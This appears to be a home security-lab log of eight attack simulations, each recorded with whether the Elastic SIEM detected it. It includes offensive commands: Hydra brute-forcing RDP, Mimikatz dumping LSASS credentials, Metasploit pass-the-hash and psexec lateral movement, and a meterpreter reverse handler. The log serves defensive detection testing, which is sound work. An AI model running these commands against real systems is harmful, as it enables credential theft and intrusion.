# Attack Simulation Log
## Home SOC Lab — Recorded Simulations

---

## Environment Details

| Component | Details |
|---|---|
| SIEM Host | Ubuntu 22.04 — ELK Stack 8.11 |
| Victim Host | Windows 10 Pro (WIN10-VICTIM) — Elastic Agent 8.11 |
| Attacker Host | Kali Linux 2024.1 — Metasploit 6.x |
| Network | Host-only adapter — 192.168.56.0/24 |

---

## Simulation Log

### SIM-001 — SSH/RDP Brute Force
- **Date:** 2024-11-14
- **Tool:** Hydra (SSH), Crowbar (RDP)
- **Command:** `hydra -l administrator -P /usr/share/wordlists/rockyou.txt 192.168.56.102 rdp`
- **Result:** Alert SOC-LAB-001 triggered after 10 failures ✅
- **Notes:** Account locked after 5 failures — Event ID 4740 observed

### SIM-002 — LSASS Credential Dump
- **Date:** 2024-11-15
- **Tool:** Mimikatz
- **Command:** `privilege::debug` → `sekurlsa::logonpasswords`
- **Result:** Sysmon Event ID 10 captured; NTLM hash harvested ✅
- **Notes:** Windows Defender disabled for simulation only

### SIM-003 — Pass-the-Hash
- **Date:** 2024-11-15
- **Tool:** Metasploit `exploit/windows/smb/psexec` with hash
- **Command:** `set SMBPass aad3b435...` (NTLM hash)
- **Result:** Alert SOC-LAB-002 (EQL sequence) triggered ✅
- **Notes:** cmd.exe spawned on TARGET2 within 2 seconds of logon

### SIM-004 — Meterpreter C2 Beacon
- **Date:** 2024-11-16
- **Tool:** Metasploit `windows/meterpreter/reverse_http`
- **Command:** `use exploit/multi/handler` → set LHOST/LPORT 4444
- **Result:** Alert SOC-LAB-003 triggered after ~10 minutes ✅
- **Notes:** 60-second beacon interval confirmed; powershell.exe parent was explorer.exe

### SIM-005 — Scheduled Task Persistence
- **Date:** 2024-11-17
- **Tool:** Atomic Red Team T1053.005
- **Command:** `Invoke-AtomicTest T1053.005`
- **Result:** Event ID 4698 captured; custom rule triggered ✅
- **Notes:** Task named "AtomicTask" — easily detectable name in real scenario

### SIM-006 — PowerShell Encoded Command
- **Date:** 2024-11-17
- **Tool:** Atomic Red Team T1059.001
- **Command:** `Invoke-AtomicTest T1059.001`
- **Result:** Script block logging (Event ID 4104) captured ⚠️ Partial
- **Notes:** Elastic prebuilt rule fired but with Medium severity — needs tuning for encoded commands specifically

### SIM-007 — LSASS Memory Dump via Task Manager
- **Date:** 2024-11-18
- **Tool:** Task Manager (manual)
- **Method:** Right-click lsass.exe → Create dump file
- **Result:** Sysmon Event 10 detected ✅
- **Notes:** Even "legitimate" LSASS dumps should alert — confirmed working

### SIM-008 — Lateral Movement via PsExec
- **Date:** 2024-11-18
- **Tool:** Metasploit `psexec_psh`
- **Result:** Event IDs 7045 (service install) + 4624 correlated ✅
- **Notes:** SYSTEM-level execution on remote host detected via service creation log

---

## Detection Summary

| Simulation | Rule Triggered | Severity | Detection Time |
|---|---|---|---|
| SIM-001 Brute Force | SOC-LAB-001 | High | ~30 seconds |
| SIM-002 LSASS Dump | Elastic Prebuilt | Medium | ~5 seconds |
| SIM-003 PtH | SOC-LAB-002 | Critical | ~5 seconds |
| SIM-004 C2 Beacon | SOC-LAB-003 | Critical | ~10 minutes |
| SIM-005 Sched Task | Custom EQL | High | ~10 seconds |
| SIM-006 PS Encoded | Elastic Prebuilt | Medium | ~8 seconds |
| SIM-007 LSASS Dump | Sysmon Rule | Medium | ~5 seconds |
| SIM-008 PsExec | SOC-LAB-002 | Critical | ~10 seconds |
